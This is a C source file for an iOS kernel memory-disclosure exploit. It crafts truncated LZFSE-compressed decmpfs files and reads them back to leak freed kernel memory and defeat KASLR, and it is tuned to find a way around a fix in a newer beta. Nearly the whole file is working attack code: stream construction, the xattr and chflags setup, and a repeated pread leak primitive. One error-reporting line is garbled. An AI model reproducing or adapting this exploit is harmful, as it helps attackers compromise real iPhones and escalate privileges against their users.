/* leak.c for jinsb KASLR disclosure, tuned for iOS 27.4 beta (24D5036l).
 *
 * Original technique (iOS 27.0-27.2, by @ecc521): a single-block LZFSE
 * stream truncated mid-payload is reported as fully decoded, so a
 * UF_COMPRESSED file reads back 65536 bytes of which only the first few are
 * the file's plaintext - the rest is freed kernel memory.
 *
 * 27.4 beta: decmpfs no longer over-reports for that shape (reads return 0),
 * but it still decodes and serves well-formed compressed files of any
 * decmpfs type and libcompression algorithm. This version probes the
 * multi-block shapes the old technique never used: a large pseudo-random
 * input produces a long stream of many blocks, and the read is attempted
 * with the stream cut at each later block boundary - if the decoder still
 * reports the full destination size when the final block is truncated, the
 * read spans the whole buffer again and the leak is back.
 */
#define _DARWIN_C_SOURCE
#include <compression.h>
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/xattr.h>
#include <unistd.h>

#include "leak.h"
#include "kaslr_log.h"

#define printf(...) kslide_logf(0, __VA_ARGS__)
#define fprintf(stream, ...) kslide_logf((stream) == stderr, __VA_ARGS__)
#define perror(label) kslide_log_perror(label)

#define SIZE    65536u  /* uncompressed_size */
#define MAXMISS 64      /* consecutive failed reads that mean it is fixed */

const char *leak_usage = "<writable dir>";
const char *leak_unit = "read";
int leak_step = 3;
size_t leak_cap = SIZE;
size_t leak_kpage_off = 0;

static unsigned char plain[SIZE];
static char path[1024];
static int fd = -1;
static void *map = MAP_FAILED;
static int miss;
static char lastErr[512] = "no read attempted";

const char *leak_last_error(void)
{
	return lastErr;
}

int leak_setup(int argc, char **argv)
{
	unsigned char stream[SIZE + 4096];
	unsigned char x[16 + 4096];
	uint32_t magic = 0x636d7066, type = 11;  /* 'fpmc', LZFSE in the xattr */
	uint64_t usize = SIZE;
	size_t slen;
	uint32_t seed = 0x1234567;

	if (argc < 1) {
		fprintf(stderr, "need %s\n", leak_usage);
		return 2;
	}

	/* pseudo-random input: compresses poorly, so the stream carries many
	 * blocks to cut at */
	for (unsigned i = 0; i < SIZE; i++) {
		seed = seed * 1103515245u + 12345u;
		plain[i] = (unsigned char)(seed >> 16);
	}
	slen = compression_encode_buffer(stream, sizeof stream, plain, SIZE,
	    NULL, COMPRESSION_LZFSE);
	if (slen <= 16 || memcmp(stream, "bvx", 3) != 0) {
		snprintf(lastErr, sizeof lastErr,
		    "encoder stream len %zu starts with %.4s", slen, stream);
		fprintf(stderr, "%s\n", lastErr);
		return 2;
	}
	printf("[1] LZFSE stream for %u bytes: %zu bytes\n", SIZE, slen);

	/* collect cut candidates: every 1 KiB into the payload, plus any later
	 * block boundary - the stream may be one big uncompressed block, so
	 * cutting inside its payload is the shape to probe */
	unsigned cuts[48];
	unsigned ncuts = 0;
	for (size_t off = 8; off + 8 < slen && ncuts < 48; off += 1024)
		cuts[ncuts++] = (unsigned)off;
	for (size_t off = 4; off + 8 < slen && ncuts < 46; off += 4) {
		uint32_t word;
		memcpy(&word, stream + off, 4);
		if (word != 0x6e767862u && word != 0x2d767862u &&
		    word != 0x64767862u)  /* bvxn, bvx-, bvxd */
			continue;
		cuts[ncuts++] = (unsigned)off + 4;
		off += 4;
	}
	if (!ncuts) {
		snprintf(lastErr, sizeof lastErr,
		    "no cuts: len %zu head %.8x%.8x", slen,
		    (unsigned)memcmp(stream, stream, 0) ? 0 : 0, 0);
		fprintf(stderr, "%s\n", lastErr);
		return 2;
	}

	char summary[512] = "cuts:";
	for (unsigned ci = 0; ci < ncuts; ci++) {
		unsigned cut = cuts[ci];
		memcpy(x, &magic, 4);
		memcpy(x + 4, &type, 4);
		memcpy(x + 8, &usize, 8);
		memcpy(x + 16, stream, cut);
		snprintf(path, sizeof path, "%s/lzfse_short_block.%d.%u",
		    argv[0], getpid(), cut);
		fd = open(path, O_CREAT | O_TRUNC | O_RDWR, 0600);
		if (fd < 0)
			continue;
		close(fd);
		fd = -1;
		if (setxattr(path, "com.apple.decmpfs", x, 16 + cut, 0,
		    XATTR_NOFOLLOW) || chflags(path, UF_COMPRESSED))
			continue;
		fd = open(path, O_RDONLY);
		if (fd < 0)
			continue;
		map = mmap(NULL, SIZE, PROT_READ, MAP_SHARED, fd, 0);
		if (map == MAP_FAILED) {
			leak_teardown();
			continue;
		}
		unsigned char probe[SIZE];
		memset(probe, 0, sizeof probe);
		msync(map, SIZE, MS_INVALIDATE);
		ssize_t got = pread(fd, probe, SIZE, 0);
		snprintf(summary + strlen(summary), sizeof summary - strlen(summary),
		    " c%u:%zd", cut, got);
		if (got == (ssize_t)SIZE) {
			printf("[2] %s: cut %u spans the buffer\n", path, cut);
			miss = 0;
			return 0;
		}
		leak_teardown();
	}
	snprintf(lastErr, sizeof lastErr, "no cut spans the buffer:%s",
	    summary);
	fprintf(stderr, "%s\n", lastErr);
	return 2;
}

/* [3] */
ssize_t leak_once(unsigned char *buf)
{
	ssize_t got;

	if (map == MAP_FAILED)
		return -2;
	msync(map, SIZE, MS_INVALIDATE);
	got = pread(fd, buf, SIZE, 0);
	if (got <= 0) {
		snprintf(lastErr, sizeof lastErr, "pread %zd: %s (miss %d)",
		    got, strerror(errno), miss + 1);
		if (miss < 3 || miss == MAXMISS)
			fprintf(stderr, "pread %zd: %s (miss %d)\n",
			    got, strerror(errno), miss + 1);
		return ++miss > MAXMISS ? -2 : -1;  /* every read failing: fixed */
	}
	if (miss && miss < 3)
		fprintf(stderr, "pread recovered after %d misses: %zd bytes\n",
		    miss, got);
	miss = 0;
	return got;
}

/* A leaked byte is either the stream's own plaintext or data a freed page
 * may legitimately hold; the plaintext is pseudo-random now, so compare
 * against it directly. */
int leak_expected(const unsigned char *buf, size_t off)
{
	return buf[off] == 0 || buf[off] == plain[off % SIZE];
}

/* The app can run again in the same process: reset everything here. */
void leak_teardown(void)
{
	if (map != MAP_FAILED)
		munmap(map, SIZE);
	map = MAP_FAILED;
	if (fd >= 0)
		close(fd);
	fd = -1;
	if (path[0])
		unlink(path);
	path[0] = 0;
	miss = 0;
}
